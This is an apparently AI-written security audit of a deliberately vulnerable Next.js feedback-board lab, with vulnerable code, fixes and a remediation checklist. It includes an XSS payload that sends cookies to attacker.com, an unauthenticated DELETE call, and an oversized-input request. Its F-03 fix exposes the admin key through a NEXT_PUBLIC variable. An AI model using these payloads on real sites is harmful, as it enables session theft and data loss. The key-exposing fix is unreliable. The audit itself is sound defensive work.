# Security & Code Quality Audit — Feedback Board

**Project:** `feedback-board-lab` (Next.js 14 · React 18 · Node.js)  
**Date:** 2026-06-29  
**Auditor:** Claude Code (automated static analysis + manual review)

---

## Summary Scorecard

| Severity     | Count |
|-------------|-------|
| 🔴 Critical  | 3     |
| 🟠 High      | 4     |
| 🟡 Medium    | 5     |
| 🟢 Low       | 4     |
| 🔵 Architectural | 3 |
| **Total**    | **19** |

---

## Table of Contents

- [Critical Findings](#critical-findings)
  - [F-01 Hardcoded Admin Secret](#f-01--hardcoded-admin-secret-in-source-code)
  - [F-02 Stored XSS via dangerouslySetInnerHTML](#f-02--stored-xss-via-dangerouslysetinnerhtml)
  - [F-03 Client-Side Authorization Bypass](#f-03--client-side-authorization-bypass)
- [High Findings](#high-findings)
  - [F-04 No Input Validation](#f-04--no-input-validation-on-post)
  - [F-05 Silent Error Swallowing](#f-05--silent-error-swallowing--data-loss-on-write-failure)
  - [F-06 No Rate Limiting](#f-06--no-rate-limiting--spam--dos-vector)
  - [F-07 Missing Security Headers](#f-07--missing-security-headers)
- [Medium Findings](#medium-findings)
  - [F-08 Race Condition on Concurrent Writes](#f-08--race-condition-on-concurrent-writes)
  - [F-09 Path Traversal Risk](#f-09--potential-path-traversal-in-file-store)
  - [F-10 Hallucination Artifact](#f-10--hallucination-artifact--undefined-function-reference)
  - [F-11 No Tests](#f-11--no-tests--zero-coverage)
  - [F-12 Unbounded GET Response](#f-12--unbounded-get-response--no-pagination)
- [Low Findings](#low-findings)
  - [F-13 No Error Handling on Client Fetch](#f-13--client-fetch-calls-have-no-error-handling)
  - [F-14 Predictable ID Generation](#f-14--predictable-id-generation-via-datenow)
  - [F-15 No .env.example](#f-15--no-envexample)
  - [F-16 No Loading / Error States in UI](#f-16--no-loading--error-states-in-ui)
- [Architectural Issues](#architectural-issues)
  - [A-01 File-Based JSON Storage](#a-01--file-based-json-storage-not-production-safe)
  - [A-02 No Authentication System](#a-02--no-authentication-system)
  - [A-03 No Observability / Logging](#a-03--no-observability--structured-logging)
- [Production Remediation Checklist](#production-remediation-checklist)

---

## Critical Findings

### F-01 · Hardcoded Admin Secret in Source Code

**File:** `app/api/feedback/route.js` · line 5  
**OWASP:** A02:2021 – Cryptographic Failures

#### Description
A plaintext admin key is hard-coded directly in the source file and committed to the repository. Any developer, intern, or CI log with read access has this credential — and it never rotates automatically.

#### Impact
Credential is leaked in git history permanently. Even if removed later, it exists in every clone made before remediation.

#### Exploit Scenario
Attacker reads repo → copies key → calls admin endpoints directly, bypassing the UI entirely.

#### Vulnerable Code
```js
// app/api/feedback/route.js
const ADMIN_KEY = 'sk-admin-12345'; // ← plaintext secret in source
```

#### Fix
```js
// app/api/feedback/route.js
const ADMIN_KEY = process.env.ADMIN_KEY;
if (!ADMIN_KEY) throw new Error('ADMIN_KEY env var is not set');
```

#### Production Steps
1. Add `ADMIN_KEY=` to `.env.local` (already in `.gitignore`).
2. Generate a strong secret: `openssl rand -hex 32`.
3. Store the value in your hosting platform's secret store (Vercel, Railway, etc.).
4. Add a startup assertion so the app refuses to boot without the key.
5. **If this was ever in a public/shared repo, rotate the key immediately** — git history preserves it forever even after deletion.

---

### F-02 · Stored XSS via dangerouslySetInnerHTML

**File:** `app/page.jsx` · line ~91  
**OWASP:** A03:2021 – Injection

#### Description
User-submitted feedback text is rendered directly as raw HTML. Any user can store a script payload that executes in every subsequent visitor's browser — a classic **Stored Cross-Site Scripting** vulnerability.

#### Impact
Session hijacking, credential theft, drive-by malware, defacement. Affects every visitor — not just the attacker.

#### Exploit Scenario
Submit feedback with text:
```html
<img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)">
```
This executes on every page load for every user until the entry is deleted.

> **Note:** The seed data in `data/feedback.example.json` already demonstrates this — Bob's entry contains `<b>bold improvements</b>` which renders as bold HTML.

#### Vulnerable Code
```jsx
{/* app/page.jsx */}
<p dangerouslySetInnerHTML={{ __html: item.text }} />
```

#### Fix
```jsx
{/* React automatically escapes text content — safe by default */}
<p>{item.text}</p>

// If rich text is a genuine product requirement, sanitize before rendering:
import DOMPurify from 'dompurify';
<p dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(item.text) }} />
```

#### Production Steps
1. Replace `dangerouslySetInnerHTML` with `{item.text}` — React escapes it automatically.
2. If markdown/rich text is required, sanitize server-side on ingestion using `sanitize-html` or `DOMPurify` (JSDOM build for Node).
3. Add a Content-Security-Policy header (see F-07) as defense-in-depth.
4. Sanitize the existing entries in `data/feedback.example.json`.

---

### F-03 · Client-Side Authorization Bypass

**Files:** `app/page.jsx` · line 6 | `app/api/feedback/route.js` · line ~50  
**OWASP:** A01:2021 – Broken Access Control

#### Description
Admin role is determined by a client-side JavaScript variable (`const isAdmin = true`). The DELETE handler trusts whatever the client sends in the request body. **Any anonymous user can delete any entry** with a single browser console command.

#### Impact
Complete loss of access control. Any user can wipe the entire feedback board.

#### Exploit Scenario
Open DevTools console on any browser and run:
```js
fetch('/api/feedback', {
  method: 'DELETE',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ id: '1700000001000', isAdmin: true })
});
// → { success: true }
```

#### Vulnerable Code
```js
// app/page.jsx — client decides the role
const isAdmin = true;

// app/api/feedback/route.js — server blindly trusts it
if (!body.isAdmin) {
  return NextResponse.json({ error: 'Forbidden' }, { status: 403 });
}
```

#### Fix
```js
// app/api/feedback/route.js — verify a server-side token
export async function DELETE(request) {
  const auth = request.headers.get('authorization');
  const token = auth?.replace('Bearer ', '');
  if (!token || token !== process.env.ADMIN_KEY) {
    return NextResponse.json({ error: 'Forbidden' }, { status: 403 });
  }
  // ... rest of handler
}

// app/page.jsx — send the real token, don't set isAdmin on client
await fetch('/api/feedback', {
  method: 'DELETE',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${process.env.NEXT_PUBLIC_ADMIN_KEY}`, // or from a session
  },
  body: JSON.stringify({ id }),
});
```

#### Production Steps
1. Remove `const isAdmin = true` from the client entirely — the client must never hold role state.
2. Implement server-side auth: DELETE verifies a `Bearer <token>` in the `Authorization` header against `process.env.ADMIN_KEY`.
3. Never trust any field in `req.body` for authorization decisions.
4. For a real multi-user app, integrate **NextAuth.js** (Auth.js) for proper session management.

---

## High Findings

### F-04 · No Input Validation on POST

**File:** `app/api/feedback/route.js` · POST handler  
**OWASP:** A03:2021 – Injection

#### Description
The POST handler writes `body.name` and `body.text` to the data store without any type checking, length constraints, or content validation. Arbitrary payloads — objects, arrays, null, or gigabyte strings — are accepted and persisted.

#### Impact
Oversized submissions exhaust disk space and server memory. Non-string types corrupt the JSON data file and break all subsequent reads.

#### Exploit Scenario
```js
fetch('/api/feedback', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ name: { "$gt": "" }, text: "A".repeat(10_000_000) })
});
// → 201 Created — corrupt data written to disk
```

#### Vulnerable Code
```js
// No validation — any shape accepted
const newItem = {
  id: Date.now().toString(),
  name: body.name,   // could be null, object, 100MB string
  text: body.text,
  createdAt: new Date().toISOString(),
};
```

#### Fix
```js
import { z } from 'zod';

const PostSchema = z.object({
  name: z.string().min(1, 'Name is required').max(100).trim(),
  text: z.string().min(1, 'Feedback is required').max(2000).trim(),
});

export async function POST(request) {
  const body = await request.json();
  const parsed = PostSchema.safeParse(body);
  if (!parsed.success) {
    return NextResponse.json(
      { error: parsed.error.flatten() },
      { status: 400 }
    );
  }
  const { name, text } = parsed.data;
  // ... rest of handler using validated data
}
```

#### Production Steps
1. Install zod: `npm install zod`.
2. Define a schema for every API route body.
3. Return HTTP 400 with structured field errors on validation failure.
4. Apply the same pattern to DELETE (validate that `id` is a non-empty string).
5. Add client-side `maxLength` attributes to inputs for better UX — but server-side is the security gate.

---

### F-05 · Silent Error Swallowing — Data Loss on Write Failure

**File:** `app/api/feedback/route.js` · lines ~39–41, ~57–60  

#### Description
Both POST and DELETE wrap their write operations in empty `catch (e) {}` blocks. If the filesystem write fails — disk full, permission error, concurrent lock — the API returns `201 Created` or `{ success: true }` while silently discarding the operation.

#### Impact
Users receive success confirmations for operations that never persisted. Data is silently lost with no error trail.

#### Vulnerable Code
```js
try {
  writeAll(items);
} catch (e) {}  // error swallowed

return NextResponse.json(newItem, { status: 201 }); // lies
```

#### Fix
```js
try {
  writeAll(items);
} catch (e) {
  console.error('[store] write failed:', e);
  return NextResponse.json(
    { error: 'Failed to save feedback. Please try again.' },
    { status: 500 }
  );
}

return NextResponse.json(newItem, { status: 201 });
```

#### Production Steps
1. Never use empty `catch` blocks. At minimum, `console.error` the exception.
2. Return HTTP 500 when a write fails — the client must know the operation did not succeed.
3. Place the error return **before** the success return, not after.
4. Add structured logging (see A-03) so write failures are observable in production.

---

### F-06 · No Rate Limiting — Spam & DoS Vector

**File:** `app/api/feedback/route.js` · POST & DELETE handlers  
**OWASP:** A05:2021 – Security Misconfiguration

#### Description
There are no limits on how many requests a single IP can make. A malicious actor or misconfigured script can flood POST to fill the disk, or DELETE in bulk to wipe all entries.

#### Impact
Disk exhaustion, memory overload, complete data wipeout.

#### Fix
```js
// middleware.js — runs on the edge before every API call
import { NextResponse } from 'next/server';
import { Ratelimit } from '@upstash/ratelimit';
import { Redis } from '@upstash/redis';

const ratelimit = new Ratelimit({
  redis: Redis.fromEnv(),
  limiter: Ratelimit.slidingWindow(10, '60 s'), // 10 requests per minute per IP
});

export async function middleware(request) {
  if (request.nextUrl.pathname.startsWith('/api/')) {
    const ip = request.ip ?? '127.0.0.1';
    const { success, reset } = await ratelimit.limit(ip);
    if (!success) {
      return new NextResponse('Too Many Requests', {
        status: 429,
        headers: { 'Retry-After': String(Math.ceil((reset - Date.now()) / 1000)) },
      });
    }
  }
}

export const config = { matcher: '/api/:path*' };
```

#### Production Steps
1. Install: `npm install @upstash/ratelimit @upstash/redis`.
2. Configure Upstash Redis and set `UPSTASH_REDIS_REST_URL` and `UPSTASH_REDIS_REST_TOKEN` env vars.
3. Apply stricter limits to mutating routes (POST/DELETE) vs. reads (GET).
4. Return HTTP 429 with a `Retry-After` header.
5. Consider a CAPTCHA for public-facing submission forms as an additional layer.

---

### F-07 · Missing Security Headers

**File:** `next.config.js` — empty configuration  
**OWASP:** A05:2021 – Security Misconfiguration

#### Description
`next.config.js` exports an empty object. None of the standard HTTP security headers are configured. Without a Content-Security-Policy, even after fixing the XSS in JSX, a future inline script injection has no browser-level guard.

#### Fix
```js
// next.config.js
const nextConfig = {
  async headers() {
    return [
      {
        source: '/(.*)',
        headers: [
          { key: 'X-Frame-Options',            value: 'DENY' },
          { key: 'X-Content-Type-Options',      value: 'nosniff' },
          { key: 'Referrer-Policy',             value: 'strict-origin-when-cross-origin' },
          { key: 'Permissions-Policy',          value: 'camera=(), microphone=(), geolocation=()' },
          {
            key: 'Strict-Transport-Security',
            value: 'max-age=63072000; includeSubDomains; preload',
          },
          {
            key: 'Content-Security-Policy',
            value: [
              "default-src 'self'",
              "script-src 'self'",
              "style-src 'self' 'unsafe-inline'",
              "img-src 'self' data:",
              "connect-src 'self'",
            ].join('; '),
          },
        ],
      },
    ];
  },
};

module.exports = nextConfig;
```

#### Production Steps
1. Add all headers above to `next.config.js`.
2. Verify deployed headers at [securityheaders.com](https://securityheaders.com) — target an A or A+ score.
3. HSTS only takes effect over HTTPS — ensure your deployment forces TLS.
4. Tighten `script-src` gradually once you confirm no inline scripts are needed.

---

## Medium Findings

### F-08 · Race Condition on Concurrent Writes

**File:** `lib/store.js` · `readAll` / `writeAll`

#### Description
The store uses a read-modify-write pattern with no locking. Two simultaneous requests both read the same snapshot, make different changes, and the last write wins — silently discarding the other operation.

#### Impact
Data loss under moderate concurrent traffic. Under load testing, entries go missing or deletes fail to persist.

#### Exploit Scenario
Two simultaneous POST requests → both read an identical snapshot → both append their item → last write overwrites the first → one entry is lost.

#### Fix Options
```js
// Option 1: In-process async mutex (single-instance only)
// npm install async-mutex
import { Mutex } from 'async-mutex';
const mutex = new Mutex();

export async function writeAll(items) {
  const release = await mutex.acquire();
  try {
    ensureFile();
    fs.writeFileSync(DATA_FILE, JSON.stringify(items, null, 2), 'utf-8');
  } finally {
    release();
  }
}

// Option 2 (better): Replace JSON file store with better-sqlite3
// npm install better-sqlite3
// SQLite handles concurrent access safely via WAL mode
```

#### Production Steps
1. For a quick fix: wrap all read-write cycles with an async mutex.
2. Better: switch to SQLite via `better-sqlite3` — it handles concurrency natively via WAL mode.
3. Best: use a proper hosted database (see A-01).

---

### F-09 · Potential Path Traversal in File Store

**File:** `lib/store.js`

#### Description
The data file path is built from static strings today, which is safe. However, `readAll`/`writeAll` have no path validation. If any future caller passes user-influenced path components, it becomes a path traversal vulnerability allowing reads/writes to arbitrary files on the server.

#### Impact
If user input ever reaches the file path, an attacker could read `/etc/passwd` or overwrite system files.

#### Fix
```js
// lib/store.js — add a path containment assertion
export function writeAll(items) {
  ensureFile();
  // Defensive: assert path stays within DATA_DIR
  const resolved = path.resolve(DATA_FILE);
  if (!resolved.startsWith(path.resolve(DATA_DIR))) {
    throw new Error('Path traversal detected');
  }
  fs.writeFileSync(resolved, JSON.stringify(items, null, 2), 'utf-8');
}
```

#### Production Steps
1. Add a `path.resolve()` containment check to both `readAll` and `writeAll`.
2. Never derive file paths from user input — use only server-controlled values.
3. Switching to a database (A-01) eliminates the entire class of file-path risks.

---

### F-10 · Hallucination Artifact — Undefined Function Reference

**File:** `app/api/feedback/route.js` · lines 7–10, 17–19

#### Description
The code references `formatRelativeTime()` — a function that was never defined, never imported, and does not exist anywhere in the project. It is guarded with a `typeof` check so the app doesn't crash, but the dead code path means `displayTime` always falls through to the raw ISO string. The comment `// from our date utils` is a fabrication.

#### Impact
Misleading codebase, dead conditional on every GET request, documentation lie. `displayTime` in the API response silently always equals `createdAt` with no indication of the intent.

#### Vulnerable Code
```js
// "from our date utils" — this file/function does not exist
displayTime: typeof formatRelativeTime === 'function'
  ? formatRelativeTime(item.createdAt)
  : item.createdAt,  // ← always falls through here
```

#### Fix
```js
// Option A: Implement the function inline
function formatRelativeTime(iso) {
  const diff = Date.now() - new Date(iso);
  const m = Math.floor(diff / 60000);
  if (m < 1)  return 'just now';
  if (m < 60) return `${m}m ago`;
  const h = Math.floor(m / 60);
  if (h < 24) return `${h}h ago`;
  return new Intl.DateTimeFormat('en', { dateStyle: 'medium' }).format(new Date(iso));
}

// Option B: Use date-fns
// npm install date-fns
import { formatDistanceToNow } from 'date-fns';
displayTime: formatDistanceToNow(new Date(item.createdAt), { addSuffix: true }),

// Option C: Remove displayTime entirely if not needed
```

#### Production Steps
1. Implement `formatRelativeTime` properly (option A or B) or remove the field entirely.
2. Remove the `typeof` guard — it existed only to hide the hallucination.
3. Remove the misleading `// from our date utils` comment.

---

### F-11 · No Tests — Zero Coverage

**Scope:** Entire project  

#### Description
There are no unit or integration tests anywhere in the project. The CI workflow runs `npm test` but there is no `"test"` script in `package.json`, so CI fails on this step for every PR. None of the security fixes above have automated regression coverage.

#### Impact
Any future change can silently re-introduce any of the 18 other vulnerabilities listed in this document with no automated safety net.

#### Fix
```json
// package.json — add test script
{
  "scripts": {
    "test": "vitest run",
    "test:watch": "vitest"
  }
}
```

```js
// __tests__/api.test.js
import { describe, it, expect } from 'vitest';
import { POST, DELETE } from '../app/api/feedback/route';

function makeRequest(body, headers = {}) {
  return new Request('http://localhost/api/feedback', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...headers },
    body: JSON.stringify(body),
  });
}

describe('POST /api/feedback', () => {
  it('returns 400 when name is missing', async () => {
    const res = await POST(makeRequest({ text: 'hello' }));
    expect(res.status).toBe(400);
  });

  it('returns 400 when text exceeds 2000 chars', async () => {
    const res = await POST(makeRequest({ name: 'Alice', text: 'x'.repeat(2001) }));
    expect(res.status).toBe(400);
  });

  it('returns 201 with valid payload', async () => {
    const res = await POST(makeRequest({ name: 'Alice', text: 'Great app!' }));
    expect(res.status).toBe(201);
  });
});

describe('DELETE /api/feedback', () => {
  it('returns 403 without Authorization header', async () => {
    const req = new Request('http://localhost/api/feedback', {
      method: 'DELETE',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id: '123' }),
    });
    const res = await DELETE(req);
    expect(res.status).toBe(403);
  });

  it('returns 403 with wrong token', async () => {
    const req = new Request('http://localhost/api/feedback', {
      method: 'DELETE',
      headers: { 'Content-Type': 'application/json', Authorization: 'Bearer wrong-token' },
      body: JSON.stringify({ id: '123' }),
    });
    const res = await DELETE(req);
    expect(res.status).toBe(403);
  });
});
```

#### Production Steps
1. Install: `npm install -D vitest`.
2. Add the `"test"` and `"test:watch"` scripts to `package.json`.
3. Write tests for every security boundary (missing fields → 400, bad auth → 403, store errors → 500).
4. The existing CI already runs `npm test` — once tests exist, CI blocks regressions automatically.

---

### F-12 · Unbounded GET Response — No Pagination

**File:** `app/api/feedback/route.js` · GET handler

#### Description
The GET endpoint returns the full contents of the feedback file on every request. As the file grows, every page load transfers the entire dataset and `readAll()` loads it all into memory simultaneously.

#### Impact
Gradual memory and bandwidth exhaustion. With 50,000 entries a single GET could transfer several megabytes and take several seconds.

#### Fix
```js
// route.js — add cursor/offset pagination
export async function GET(request) {
  const { searchParams } = new URL(request.url);
  const page  = Math.max(1, parseInt(searchParams.get('page') ?? '1', 10));
  const limit = Math.min(50, parseInt(searchParams.get('limit') ?? '20', 10));
  const offset = (page - 1) * limit;

  const all   = readAll();
  const slice = all.slice(offset, offset + limit);

  return NextResponse.json(slice, {
    headers: {
      'X-Total-Count': String(all.length),
      'X-Page': String(page),
    },
  });
}
```

#### Production Steps
1. Add `?page=&limit=` query parameter support and slice before returning.
2. Return `X-Total-Count` so the client can render a paginator.
3. Default page size of 20; cap at 50 to prevent abuse.
4. For production with a real database: use `LIMIT / OFFSET` or cursor-based pagination.

---

## Low Findings

### F-13 · Client Fetch Calls Have No Error Handling

**File:** `app/page.jsx` · `handleSubmit`, `handleDelete`, `loadFeedback`

#### Description
All three async operations use `await fetch()` with no `try/catch` and no check of `res.ok`. A network error or a 5xx response silently fails — the user sees "Submitted!" even when the operation errored.

#### Vulnerable Code
```js
await fetch('/api/feedback', { ... });
setStatus('Submitted!'); // shown even if fetch threw or returned 500
```

#### Fix
```js
async function handleSubmit(e) {
  e.preventDefault();
  setStatus('Submitting...');
  try {
    const res = await fetch('/api/feedback', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name, text }),
    });
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      setStatus(`Error: ${err.error ?? 'Something went wrong'}`);
      return;
    }
    setName('');
    setText('');
    setStatus('Submitted!');
    loadFeedback();
  } catch {
    setStatus('Network error — please try again.');
  }
}
```

#### Production Steps
1. Wrap all fetch calls in `try/catch` and check `res.ok`.
2. Add an `error` state to the component and display it prominently.
3. Distinguish network errors (no response) from API errors (4xx/5xx) for better user messaging.

---

### F-14 · Predictable ID Generation via Date.now()

**File:** `app/api/feedback/route.js` · POST handler

#### Description
Entry IDs are generated with `Date.now().toString()`. IDs are sequential, predictable millisecond timestamps. An attacker can enumerate IDs to target specific entries for deletion by probing timestamps near creation time.

#### Vulnerable Code
```js
id: Date.now().toString()
// → "1700000001000" — predictable, sequential
```

#### Fix
```js
import { randomUUID } from 'node:crypto'; // built-in, no install needed

id: randomUUID()
// → "f47ac10b-58cc-4372-a567-0e02b2c3d479" — unpredictable
```

#### Production Steps
1. Replace `Date.now().toString()` with `crypto.randomUUID()` (Node.js built-in, no dependency needed).
2. Alternatively use `nanoid` for shorter IDs: `npm install nanoid`.
3. UUID v4 also aligns with most databases' primary key conventions when migrating later.

---

### F-15 · No .env.example

**Location:** Project root

#### Description
There is no `.env.example` file documenting the required environment variables. A new developer cloning the repo has no indication of which env vars are needed and will hit cryptic runtime errors rather than a clear setup guide.

#### Fix
```bash
# .env.example — commit this file (no real values)
# Copy to .env.local and fill in real values before running

# Required: Admin token for the DELETE endpoint
# Generate with: openssl rand -hex 32
ADMIN_KEY=replace-with-output-of-openssl-rand-hex-32
```

#### Production Steps
1. Create `.env.example` at the project root with every required variable and a placeholder value.
2. Document each variable with a one-line comment explaining what it does and how to generate it.
3. Add a note in `README.md` to `cp .env.example .env.local` as the first setup step.

---

### F-16 · No Loading / Error States in UI

**File:** `app/page.jsx`

#### Description
The component has no loading indicator while fetching the feedback list, no skeleton state, and no error boundary. A slow connection or failed initial load leaves users seeing "No feedback yet" — indistinguishable from a genuinely empty board. The submit button can also be double-clicked during submission.

#### Fix
```jsx
const [isLoading, setIsLoading] = useState(true);
const [fetchError, setFetchError] = useState('');

async function loadFeedback() {
  setIsLoading(true);
  setFetchError('');
  try {
    const res = await fetch('/api/feedback');
    if (!res.ok) throw new Error('Failed to load');
    const data = await res.json();
    setFeedbackList(data);
  } catch {
    setFetchError('Could not load feedback. Please refresh.');
  } finally {
    setIsLoading(false);
  }
}

// In JSX:
{isLoading && <p style={{ color: '#888' }}>Loading…</p>}
{fetchError && <p style={{ color: '#c00' }}>{fetchError}</p>}
{!isLoading && !fetchError && feedbackList.length === 0 && <p>No feedback yet.</p>}
```

#### Production Steps
1. Add `isLoading` and `fetchError` states.
2. Disable the submit button while a submission is in flight (`disabled={isSubmitting}`).
3. Auto-clear the success status message after ~3 seconds with a `setTimeout`.
4. For a polished feel, add skeleton cards while the list loads.

---

## Architectural Issues

### A-01 · File-Based JSON Storage — Not Production-Safe

#### Description
The JSON file store is unsuitable for production. It has no transactions, no concurrent-write safety, can be corrupted by a single interrupted write, and does not survive horizontal scaling (multiple server instances running simultaneously each have their own file).

#### Recommended Migration
```js
// lib/store.js — swap backend to better-sqlite3 (single-server)
// npm install better-sqlite3
import Database from 'better-sqlite3';

const db = new Database('data/feedback.db');
db.exec(`CREATE TABLE IF NOT EXISTS feedback (
  id TEXT PRIMARY KEY,
  name TEXT NOT NULL,
  text TEXT NOT NULL,
  createdAt TEXT NOT NULL
)`);

export function readAll() {
  return db.prepare('SELECT * FROM feedback ORDER BY createdAt DESC').all();
}

export function writeOne(item) {
  db.prepare('INSERT INTO feedback VALUES (@id, @name, @text, @createdAt)').run(item);
}

export function deleteById(id) {
  db.prepare('DELETE FROM feedback WHERE id = ?').run(id);
}
```

> The `readAll`/`writeAll` interface is already cleanly abstracted in `lib/store.js`, so swapping the backend is a one-file change. For cloud deployments, consider **Turso**, **PlanetScale**, **Supabase**, or **Railway PostgreSQL**.

---

### A-02 · No Authentication System

#### Description
The current "admin" concept is a single shared plaintext key. There are no user accounts, no session management, no password hashing, and no token expiry. This is fine for a prototype; it is not acceptable for production.

#### Recommended Approach
Integrate **Auth.js** (NextAuth.js v5) — the idiomatic choice for Next.js App Router:

```js
// app/api/auth/[...nextauth]/route.js
import NextAuth from 'next-auth';
import Credentials from 'next-auth/providers/credentials';

export const { handlers, auth } = NextAuth({
  providers: [
    Credentials({
      async authorize(credentials) {
        // verify against hashed password in DB
        // return user object or null
      },
    }),
  ],
});

// In DELETE handler — check session
import { auth } from '../../../api/auth/[...nextauth]/route';

export async function DELETE(request) {
  const session = await auth();
  if (!session?.user?.isAdmin) {
    return NextResponse.json({ error: 'Forbidden' }, { status: 403 });
  }
  // ...
}
```

---

### A-03 · No Observability / Structured Logging

#### Description
The application uses no structured logging, no request tracing, and no error monitoring. Silent failures (F-05) become impossible to diagnose in production without logs. There is no way to know how many requests are failing, how long operations take, or whether a write failed.

#### Recommended Approach
```js
// lib/logger.js
import pino from 'pino'; // npm install pino
export const logger = pino({ level: process.env.LOG_LEVEL ?? 'info' });

// In route.js
import { logger } from '../../../lib/logger';

try {
  writeAll(items);
  logger.info({ id: newItem.id }, 'feedback written');
} catch (e) {
  logger.error({ err: e }, 'feedback write failed');
  return NextResponse.json({ error: 'Failed to save' }, { status: 500 });
}
```

Add **Sentry** for runtime error monitoring:
```js
// npm install @sentry/nextjs
// npx @sentry/wizard@latest -i nextjs
// Sentry catches unhandled exceptions and reports them with stack traces
```

---

## Production Remediation Checklist

### Security (do these first)
- [ ] Move `ADMIN_KEY` to environment variables — never commit secrets
- [ ] Replace `dangerouslySetInnerHTML` with plain `{item.text}` rendering
- [ ] Implement server-side Bearer token authentication for DELETE
- [ ] Add `zod` input validation to all API routes (400 on failure)
- [ ] Add security headers in `next.config.js` (CSP, HSTS, X-Frame-Options)
- [ ] Implement rate limiting via Next.js middleware (Upstash + sliding window)
- [ ] **Rotate any secrets that were ever committed to version control**
- [ ] Create `.env.example` documenting all required variables

### Code Quality
- [ ] Replace all empty `catch (e) {}` blocks with error logging + HTTP 500 response
- [ ] Install Vitest and write tests covering every security boundary
- [ ] Implement `formatRelativeTime` properly or remove the dead code and misleading comment
- [ ] Replace `Date.now().toString()` IDs with `crypto.randomUUID()`
- [ ] Add `try/catch` and `res.ok` checks to all client-side fetch calls
- [ ] Add loading and error states to the feedback list and submit form
- [ ] Add pagination (`?page=&limit=`) to the GET endpoint

### Architecture
- [ ] Replace JSON file store with SQLite (`better-sqlite3`) or a hosted database
- [ ] Implement proper authentication with NextAuth.js (Auth.js)
- [ ] Add structured logging with Pino and error monitoring with Sentry
- [ ] Add a write mutex or use a database to eliminate race conditions on concurrent writes

---

*19 findings across 5 severity levels. Fix Critical and High issues before any production deployment.*
